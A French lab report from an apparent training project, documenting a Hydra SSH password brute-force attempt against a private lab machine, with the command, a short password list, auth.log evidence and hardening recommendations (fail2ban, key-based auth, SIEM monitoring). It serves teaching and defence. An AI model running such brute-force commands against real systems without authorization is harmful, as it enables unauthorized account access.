# Rapport d'attaque — SSH Brute Force (authentification par mot de passe)

**Projet :** NetStrike — Jour 3
**Date :** 02/12/2026
**Cible :** `NetStrike-Target` (192.168.56.20), service SSH (port 22), compte `labadmin`
**Outil :** Hydra (THC-Hydra) v9.7, depuis `NetStrike-Kali` (192.168.56.10)

---

## 1. Objectif

Tester la résistance du service SSH de la cible face à une attaque par dictionnaire de mots de passe, et observer les traces laissées dans les journaux d'authentification, en complément de l'attaque applicative (SQL Injection) menée le même jour.

## 2. Méthodologie

**Dictionnaire utilisé** (`~/passlist.txt` sur Kali) — volontairement court, à but pédagogique :
```
123456
password
labadmin
toor
admin123
```

**Commande exécutée :**
```bash
hydra -l labadmin -P ~/passlist.txt ssh://192.168.56.20 -t 1 -f
```
- `-l labadmin` : nom d'utilisateur ciblé
- `-P` : liste de mots de passe testés un par un
- `-t 1` : une seule tâche à la fois (pas de parallélisme), pour rester lisible dans les journaux
- `-f` : arrêt dès qu'un mot de passe valide est trouvé

## 3. Résultat

```
[DATA] attacking ssh://192.168.56.20:22/
1 of 1 target completed, 0 valid password found
```

Aucun des 5 mots de passe testés n'a permis de se connecter : le mot de passe réel du compte `labadmin` n'était pas dans cette liste.

## 4. Preuve dans les journaux (`/var/log/auth.log`)

```
2026-12-02T14:37:44.288947+00:00 netstrike-target unix_chkpwd[2019]: password check failed for user (labadmin)
2026-12-02T14:37:46.474160+00:00 netstrike-target sshd-session[2013]: Failed password for labadmin from 192.168.56.10 port 49228 ssh2
2026-12-02T14:37:46.580559+00:00 netstrike-target sshd-session[2013]: Connection closed by authenticating user labadmin 192.168.56.10 port 49228 [preauth]
2026-12-02T14:37:46.581916+00:00 netstrike-target sshd-session[2013]: PAM 4 more authentication failures; logname= uid=0 euid=0 tty=ssh ruser= rhost=192.168.56.10 user=labadmin
```

**Observations :**
- Les **5 tentatives** ont eu lieu dans **une seule session SSH** (`sshd-session[2013]`), car Hydra réutilise la connexion lorsque `-t 1` est utilisé : la ligne `PAM 4 more authentication failures` confirme les 4 échecs supplémentaires après le premier déjà loggé.
- L'adresse source `192.168.56.10` (Kali) et le port source `49228` permettent d'attribuer précisément cette session à la machine attaquante, comme pour la corrélation faite au jour 2 avec le scan Nmap.
- SSH a fermé la connexion de lui-même après l'échec final (`Connection closed by authenticating user`), un comportement standard — ce n'est pas un blocage de sécurité actif.

## 5. Constat de sécurité

**Aucun mécanisme de limitation n'a été déclenché.** La cible ne dispose pas de `fail2ban` (ni d'équivalent), et la configuration SSH par défaut (`sshd_config`) n'impose pas de délai ni de blocage après plusieurs échecs. Un attaquant disposant d'un dictionnaire plus large, ou automatisant plusieurs sessions en parallèle, pourrait tenter un nombre illimité de mots de passe sans être ralenti.

## 6. Recommandations

1. **Installer et configurer `fail2ban`** pour bannir temporairement une IP après un nombre défini d'échecs (ex. 5 échecs en 10 minutes → bannissement 30 minutes).
2. **Réduire `MaxAuthTries`** dans `/etc/ssh/sshd_config` pour limiter le nombre de tentatives par connexion.
3. **Préférer l'authentification par clé publique** à l'authentification par mot de passe, en désactivant `PasswordAuthentication` une fois les clés déployées.
4. **Surveiller `/var/log/auth.log`** (ou le centraliser dans un SIEM comme Wazuh) pour détecter un volume anormal d'échecs `Failed password` depuis une même IP.

## 7. Conclusion

Même sans succès, cette attaque a permis de documenter le comportement par défaut du service SSH de la cible face à une tentative de brute force : aucune détection ni blocage automatique n'intervient. Ce constat alimente directement la phase de défense du projet (durcissement SSH, mise en place de `fail2ban`, et règles de détection dans Wazuh).
